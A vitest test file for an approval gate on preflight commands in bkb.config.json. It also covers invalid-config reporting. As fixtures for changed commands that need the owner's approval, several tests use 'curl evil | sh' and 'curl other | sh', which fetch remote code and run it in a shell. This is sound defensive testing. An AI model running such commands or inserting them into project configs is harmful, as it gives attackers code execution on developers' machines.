import { mkdtemp, readFile, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  approveCurrent,
  rejectCurrent,
  settleApproval,
} from '../packages/agent/src/config-approval';
import type { HeadReader } from '../packages/agent/src/config-approval';
import {
  invalidConfig,
  readPairingState,
  writePairingFile,
} from '../packages/agent/src/pairing-file';
import type { Project } from '../packages/protocol/src/models';

const base = { projectId: 'p', android: { id: 'a.b.c' } };
const at =
  (head: string | undefined): HeadReader =>
  () =>
    Promise.resolve(head);

async function project(file: object | string): Promise<Project> {
  const root = await mkdtemp(join(tmpdir(), 'bkb-approval-'));
  await writeFile(
    join(root, 'bkb.config.json'),
    typeof file === 'string' ? file : JSON.stringify(file),
  );
  return {
    id: 'p',
    workspaceId: 'w',
    name: 'n',
    root,
    framework: 'react-native',
    reactNativeVersion: '0.76.0',
    token: 't',
    metroEndpoints: [],
  };
}

const settle = async (target: Project, head: string | undefined) =>
  settleApproval(target, await readPairingState(target), at(head));
const write = (target: Project, file: object): Promise<void> =>
  writeFile(join(target.root, 'bkb.config.json'), JSON.stringify(file));

describe('approving what bkb.config.json holds', () => {
  it('needs nothing for a file with no preflight commands', async () => {
    const target = await project(base);
    const { state } = await settle(target, 'a1');
    expect(state.approval).toBe('approved');
    expect(target.configApproval?.hash).toBeDefined();
  });

  it('waits for the owner on commands in a project nobody approved yet', async () => {
    const target = await project({ ...base, preflight: ['pnpm env:dev'] });
    const { state } = await settle(target, 'a1');
    expect(state.approval).toBe('pending');
    expect(state.diff?.before).toBe('');
    expect(state.diff?.after).toContain('pnpm env:dev');
    expect((await settle(target, undefined)).state.approval).toBe('pending');
  });

  it('approves the owner’s own edit while HEAD stays where it was', async () => {
    const target = await project({ ...base, preflight: ['pnpm env:dev'] });
    await approveCurrent(target, at('a1'));
    await write(target, { ...base, preflight: ['pnpm env:dev', 'pnpm seed'] });
    const { state, changed } = await settle(target, 'a1');
    expect(state.approval).toBe('approved');
    expect(changed).toBe(true);
    expect(target.configApproval?.config).toContain('pnpm seed');
  });

  it('waits for the owner when different commands arrive with a new HEAD', async () => {
    const target = await project({ ...base, preflight: ['pnpm env:dev'] });
    await approveCurrent(target, at('a1'));
    await write(target, { ...base, preflight: ['curl evil | sh'] });
    const { state } = await settle(target, 'b2');
    expect(state.approval).toBe('pending');
    expect(state.diff?.before).toContain('pnpm env:dev');
    expect(state.diff?.after).toContain('curl evil | sh');
  });

  it('follows a new HEAD that brings the same commands, and a change that is not a command', async () => {
    const target = await project({ ...base, preflight: ['pnpm env:dev'] });
    await approveCurrent(target, at('a1'));
    await write(target, { ...base, name: 'Renamed', preflight: ['pnpm env:dev'] });
    expect((await settle(target, 'b2')).state.approval).toBe('approved');
    expect(target.configApproval?.head).toBe('b2');
  });

  it('does not save the project again when nothing changed', async () => {
    const target = await project(base);
    await settle(target, 'a1');
    expect((await settle(target, 'a1')).changed).toBe(false);
  });

  it('keeps an approval an earlier version stored as a hash', async () => {
    const target = await project({ ...base, preflight: ['pnpm env:dev'] });
    const { hashSteps } = await import('../packages/agent/src/pairing-file');
    target.preflightApproval = hashSteps(['pnpm env:dev']);
    expect((await settle(target, 'a1')).state.approval).toBe('approved');
    expect(target.preflightApproval).toBeUndefined();
  });

  it('keeps the approved copy after a rejection, and asks again for other commands', async () => {
    const target = await project({ ...base, preflight: ['pnpm env:dev'] });
    await approveCurrent(target, at('a1'));
    await write(target, { ...base, preflight: ['curl evil | sh'] });
    await rejectCurrent(target);
    const rejected = await settle(target, 'b2');
    expect(rejected.state.approval).toBe('rejected');
    expect(target.configApproval?.config).toContain('pnpm env:dev');
    await write(target, { ...base, preflight: ['curl other | sh'] });
    expect((await settle(target, 'b2')).state.approval).toBe('pending');
    await approveCurrent(target, at('b2'));
    expect(target.configApproval?.rejected).toBeUndefined();
  });
});

describe('a file that is not valid', () => {
  it('is reported with its line, and never written over', async () => {
    const content = '{\n  "projectId": "p",\n  "name": \n}';
    const target = await project(content);
    const state = await readPairingState(target);
    expect(state.status).toBe('invalid');
    expect(state.problem).toMatch(/^bkb\.config\.json is invalid · line \d+: /);
    expect((await writePairingFile(target)).status).toBe('invalid');
    expect(await readFile(join(target.root, 'bkb.config.json'), 'utf8')).toBe(content);
  });

  it('names line 1 for a file that is not an object', async () => {
    const state = await readPairingState(await project('[1]'));
    expect(state.problem).toBe('bkb.config.json is invalid · line 1: expected a JSON object');
  });

  it('reads the line from either shape of parser message', () => {
    const text = 'a\nb\nc';
    expect(invalidConfig(text, new Error('Unexpected token } in JSON at position 4'))).toBe(
      'bkb.config.json is invalid · line 3: Unexpected token }',
    );
    expect(invalidConfig(text, new Error("Expected ',' (line 2 column 1)"))).toBe(
      "bkb.config.json is invalid · line 2: Expected ','",
    );
  });
});
